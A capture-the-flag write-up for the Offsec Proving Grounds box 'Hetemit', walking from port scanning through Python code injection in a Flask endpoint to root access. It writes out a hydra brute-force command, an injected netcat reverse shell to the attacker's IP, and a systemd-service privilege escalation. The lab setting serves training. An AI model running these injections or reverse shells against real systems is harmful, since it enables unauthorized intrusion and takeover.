# HETEMIT — Offsec Proving Grounds Writeup

---

## 1. Recon

### Target Information

| Field | Value |
|-------|-------|
| **IP Address** | `192.168.198.117` |
| **Hostname** | `hetemit` |
| **Operating System** | centos |

---

## 2. Scanning

### Nmap — Port Discovery & Service Enumeration

> ⚠️ Full Nmap output not captured.

### Open Ports Summary

```
21/tcp    open  ftp         syn-ack ttl 61 vsftpd 3.0.3
22/tcp    open  ssh         syn-ack ttl 61 OpenSSH 8.0 (protocol 2.0)
80/tcp    open  http        syn-ack ttl 61 Apache httpd 2.4.37 ((centos))
139/tcp   open  netbios-ssn syn-ack ttl 61 Samba smbd 4.6.2
445/tcp   open  netbios-ssn syn-ack ttl 61 Samba smbd 4.6.2
18000/tcp open  biimenu?    syn-ack ttl 61
50000/tcp open  http        syn-ack ttl 61 Werkzeug httpd 1.0.1 (Python 3.6.8)
```

---

## 3. Enumeration

```bash
# FTP
21/tcp    open  ftp         syn-ack ttl 61 vsftpd 3.0.3
------------------------------------------------------------------------------------------------------------------
- anonymous login check
sudo ftp ftp://anonymous:anonymous@$ip
	- Login successful
	- Unable to list contents :( | 229 Entering Extended Passive Mode (|||9867|)
- Bruteforce default creds
sudo hydra -v -C /usr/share/seclists/Passwords/Default-Credentials/ftp-betterdefaultpasslist.txt -f ftp://$ip
	- [21][ftp] host: 192.168.198.117   login: anonymous   password: anonymous                      


# SMB
139/tcp   open  netbios-ssn syn-ack ttl 61 Samba smbd 4.6.2
445/tcp   open  netbios-ssn syn-ack ttl 61 Samba smbd 4.6.2
------------------------------------------------------------------------------------------------------------------
- Listing shares using smbclient
sudo smbclient -L $ip
Anonymous login successful
Sharename       Type      Comment
---------       ----      -------
print$          Disk      Printer Drivers
Cmeeks          Disk      cmeeks Files
IPC$            IPC       IPC Service (Samba 4.11.2)

- Listing shares using enum4linux
sudo enum4linux -a $ip
//192.168.198.117/print$        Mapping: DENIED Listing: N/A Writing: N/A
//192.168.198.117/Cmeeks        Mapping: OK Listing: DENIED Writing: N/A
//192.168.198.117/IPC$  Mapping: N/A Listing: N/A Writing: N/A

- Accessing share //192.168.198.117/Cmeeks using smbclient
sudo smbclient //$ip/Cmeeks
Anonymous login successful
smb: \> dir
NT_STATUS_ACCESS_DENIED listing \*
	- Unable to find files :(
touch test.txt
smb: \> put test.txt 
NT_STATUS_ACCESS_DENIED opening remote file \test.txt
	- Unable to upload files :(

# HTTP
80/tcp    open  http        syn-ack ttl 61 Apache httpd 2.4.37 ((centos))
------------------------------------------------------------------------------------------------------------------
- Apache test page


50000/tcp open  http        syn-ack ttl 61 Werkzeug httpd 1.0.1 (Python 3.6.8)
------------------------------------------------------------------------------------------------------------------
- env 
export url=http://$ip:50000

- whatweb
HTTPServer[Werkzeug/1.0.1 Python/3.6.8], IP[192.168.198.117], Python[3.6.8], Werkzeug[1.0.1]

- curl
sudo curl -vs $url
{'/generate', '/verify'}
sudo curl -vs $url/generate
{'email@domain'}
sudo curl -vs $url/verify
{'code'}

- Sending data to code to see if it executes
sudo curl -s $url/verify --data 'code=7*7'
49
	- Code executed as 7*7=49 did the math
	- Since its a python server - check for python code execution
# Reference - https://stackoverflow.com/questions/89228/how-do-i-execute-a-program-or-call-a-system-command
- Check able to get request from machine to our kali machine
sudo nc -nvlp 80
sudo curl -s $url/verify --data 'code=os.system("wget 192.168.45.203")'
connect to [192.168.45.203] from (UNKNOWN) [192.168.198.117] 58436
GET / HTTP/1.1
User-Agent: Wget/1.19.5 (linux-gnu)
Accept: */*
Accept-Encoding: identity
Host: 192.168.45.203
Connection: Keep-Alive

# ?
18000/tcp open  biimenu?    syn-ack ttl 61
------------------------------------------------------------------------------------------------------------------

# SSH
22/tcp    open  ssh         syn-ack ttl 61 OpenSSH 8.0 (protocol 2.0)
------------------------------------------------------------------------------------------------------------------


```

---

## 4. Exploitation — Initial Foothold

```bash
# Reverse Shell
sudo nc -nvlp 80
sudo curl -s $url/verify --data 'code=os.system("nc -e /bin/bash 192.168.45.203 80")'
connect to [192.168.45.203] from (UNKNOWN) [192.168.198.117] 58440
id
uid=1000(cmeeks) gid=1000(cmeeks) groups=1000(cmeeks)
whoami
cmeeks

# Users with bash shell
root:x:0:0:root:/root:/bin/bash
cmeeks:x:1000:1000::/home/cmeeks:/bin/bash
postgres:x:26:26:PostgreSQL Server:/var/lib/pgsql:/bin/bash
```

---

## 5. Privilege Escalation

```bash
# sudo -l
(root) NOPASSWD: /sbin/halt, /sbin/reboot, /sbin/poweroff

# Running linpeas.sh
You have write privileges over /etc/systemd/system/pythonapp.service
cat /etc/systemd/system/pythonapp.service
[Unit]
Description=Python App
After=network-online.target

[Service]
Type=simple
WorkingDirectory=/home/cmeeks/restjson_hetemit
ExecStart=flask run -h 0.0.0.0 -p 50000
TimeoutSec=30
RestartSec=15s
User=Cmeeks
ExecReload=/bin/kill -USR1 $MAINPID
Restart=on-failure

[Install]
WantedBy=multi-user.target

# Privesc
- Change User=Cmeeks to User=root
sudo /sbin/reboot

- Get reverse shell as root user
sudo nc -nvlp 80
sudo curl -s $url/verify --data 'code=os.system("nc -e /bin/bash 192.168.45.203 80")'

# root
```

---

## 6. Root / Administrator — Pwned! 🏴

> Root/Administrator shell obtained. See privilege escalation section for full chain.

---

*Writeup organized by: Recon → Scanning → Enumeration → Exploitation → Privilege Escalation → Root/Administrator*